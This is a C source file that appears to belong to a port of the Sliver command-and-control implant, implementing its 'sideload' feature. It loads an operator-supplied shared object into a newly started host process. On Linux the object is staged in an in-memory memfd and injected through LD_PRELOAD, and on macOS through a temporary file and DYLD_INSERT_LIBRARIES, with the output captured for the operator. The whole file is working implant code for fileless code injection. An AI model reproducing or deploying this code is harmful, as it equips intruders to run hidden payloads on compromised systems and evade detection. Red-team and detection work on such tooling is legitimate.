/* src/platform/posix/sideload.c - LD_PRELOAD based sideload (reference: task_linux.go Sideload).
 *
 * Linux: the shared object is written into a memfd, the host process is started with
 * LD_PRELOAD=/proc/<implant pid>/fd/<fd> and LD_PARAMS=<args joined by space>, and the
 * implant waits for it to exit. A non-empty stderr is reported as the error, stdout is
 * the result (same as the Go reference).
 * macOS: same idea with a temporary file + DYLD_INSERT_LIBRARIES + LD_PARAMS.
 */
#if defined(_WIN32)
#error "src/platform/posix/sideload.c must not be compiled for win32 targets"
#endif

#define _GNU_SOURCE 1

#include "sliver/sideload.h"

#include "sliver/log.h"
#include "sliver/proc.h"

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#if defined(__linux__)
#include <sys/mman.h>
#endif

/* Go's strings.Split(joined, " "): "" yields one empty token, consecutive spaces yield
 * empty tokens. Tokens point into `copy`. */
static size_t split_args(const char *joined, char *copy, size_t cap, char **tokens, size_t max) {
  size_t n = 0;
  size_t len;
  char *p;

  if (joined == NULL) {
    joined = "";
  }
  len = strlen(joined);
  if (len >= cap) {
    len = cap - 1;
  }
  memcpy(copy, joined, len);
  copy[len] = 0;
  if (max == 0) {
    return 0;
  }
  p = copy;
  tokens[n++] = p;
  for (; *p != 0; ++p) {
    if (*p == ' ') {
      *p = 0;
      if (n < max) {
        tokens[n++] = p + 1;
      }
    }
  }
  return n;
}

static void set_err(sliver_buf_t *err, const char *msg) {
  if (err->len == 0) {
    (void)sliver_buf_append(err, msg, strlen(msg));
  }
}

static int write_all(int fd, const unsigned char *data, size_t len) {
  while (len > 0) {
    ssize_t w = write(fd, data, len);
    if (w < 0) {
      if (errno == EINTR) {
        continue;
      }
      return -1;
    }
    data += w;
    len -= (size_t)w;
  }
  return 0;
}

int sliver_sideload_run(const sliver_sideload_req_t *req, sliver_buf_t *captured, sliver_buf_t *err,
                        uint32_t *pid, uint32_t *status) {
  const char *argv[SLIVER_EXEC_MAX_ARGS];
  char argcopy[1024];
  char *tokens[SLIVER_EXEC_MAX_ARGS];
  size_t argc = 0;
  size_t ntokens;
  size_t i;
  int rc;

  if (req == NULL || req->process_name == NULL || req->process_name[0] == 0) {
    set_err(err, "sideload: ProcessName is required");
    return SLIVER_SIDELOAD_FAILED;
  }
  if (req->data == NULL || req->data_len == 0) {
    set_err(err, "sideload: Data is required");
    return SLIVER_SIDELOAD_FAILED;
  }

  argv[argc++] = req->process_name;
  ntokens = split_args(req->process_args, argcopy, sizeof(argcopy), tokens, SLIVER_EXEC_MAX_ARGS - 1);
  for (i = 0; i < ntokens && argc < SLIVER_EXEC_MAX_ARGS - 1; ++i) {
    argv[argc++] = tokens[i];
  }
  argv[argc] = NULL;

  {
    sliver_exec_env_t env[2];
    char path[512];
    int fd = -1;
    int unlink_path = 0;

    memset(env, 0, sizeof(env));
#if defined(__linux__)
    {
      char name[32];
      (void)snprintf(name, sizeof(name), "sl-%d", (int)getpid());
      fd = (int)memfd_create(name, MFD_CLOEXEC);
      if (fd < 0) {
        set_err(err, "sideload: memfd_create failed");
        return SLIVER_SIDELOAD_FAILED;
      }
      (void)snprintf(path, sizeof(path), "/proc/%d/fd/%d", (int)getpid(), fd);
      (void)snprintf(env[0].key, sizeof(env[0].key), "LD_PRELOAD");
      (void)snprintf(env[1].key, sizeof(env[1].key), "LD_PARAMS");
    }
#elif defined(__APPLE__)
    {
      char tmpl[] = "/tmp/sl-XXXXXX";
      fd = mkstemp(tmpl);
      if (fd < 0) {
        set_err(err, "sideload: mkstemp failed");
        return SLIVER_SIDELOAD_FAILED;
      }
      (void)snprintf(path, sizeof(path), "%s", tmpl);
      unlink_path = 1;
      (void)snprintf(env[0].key, sizeof(env[0].key), "DYLD_INSERT_LIBRARIES");
      (void)snprintf(env[1].key, sizeof(env[1].key), "LD_PARAMS");
    }
#else
    set_err(err, "sideload: not implemented on this platform");
    return SLIVER_SIDELOAD_UNSUPPORTED;
#endif
    if (write_all(fd, req->data, req->data_len) != 0) {
      (void)close(fd);
      if (unlink_path) {
        (void)unlink(path);
      }
      set_err(err, "sideload: cannot write the shared object");
      return SLIVER_SIDELOAD_FAILED;
    }
    (void)fchmod(fd, 0755);
    (void)snprintf(env[0].value, sizeof(env[0].value), "%s", path);
    (void)snprintf(env[1].value, sizeof(env[1].value), "%s", req->args != NULL ? req->args : "");

    rc = sliver_proc_exec(req->process_name, argv, argc, 1, captured, err, pid, status, 0, env, 2, 1);
    (void)close(fd);
    if (unlink_path) {
      (void)unlink(path);
    }
    if (rc != 0) {
      if (err->len == 0) {
        set_err(err, "sideload: cannot start the host process");
      }
      return SLIVER_SIDELOAD_FAILED;
    }
  }
  return SLIVER_SIDELOAD_OK;
}

int sliver_spawndll_run(const sliver_sideload_req_t *req, sliver_buf_t *captured, sliver_buf_t *err,
                        uint32_t *pid, uint32_t *status) {
  (void)req;
  (void)captured;
  (void)pid;
  (void)status;
  set_err(err, "spawndll: not implemented on this platform");
  return SLIVER_SIDELOAD_UNSUPPORTED;
}
